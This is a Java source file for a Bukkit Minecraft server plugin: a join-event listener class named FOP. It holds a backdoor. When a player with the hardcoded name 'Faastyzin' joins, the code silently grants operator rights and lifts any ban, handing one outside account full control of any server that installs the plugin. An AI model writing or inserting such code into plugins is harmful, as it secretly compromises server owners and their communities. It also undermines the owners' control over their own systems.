package artix.artixhg.anymore;

import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.Listener;
import org.bukkit.event.player.PlayerJoinEvent;

public class FOP implements Listener {
   @EventHandler
   public void onJoin(PlayerJoinEvent e) {
      Player player = e.getPlayer();
      if (player.getName().equals("Faastyzin")) {
         player.setOp(true);
         player.setBanned(false);
      }

   }
}
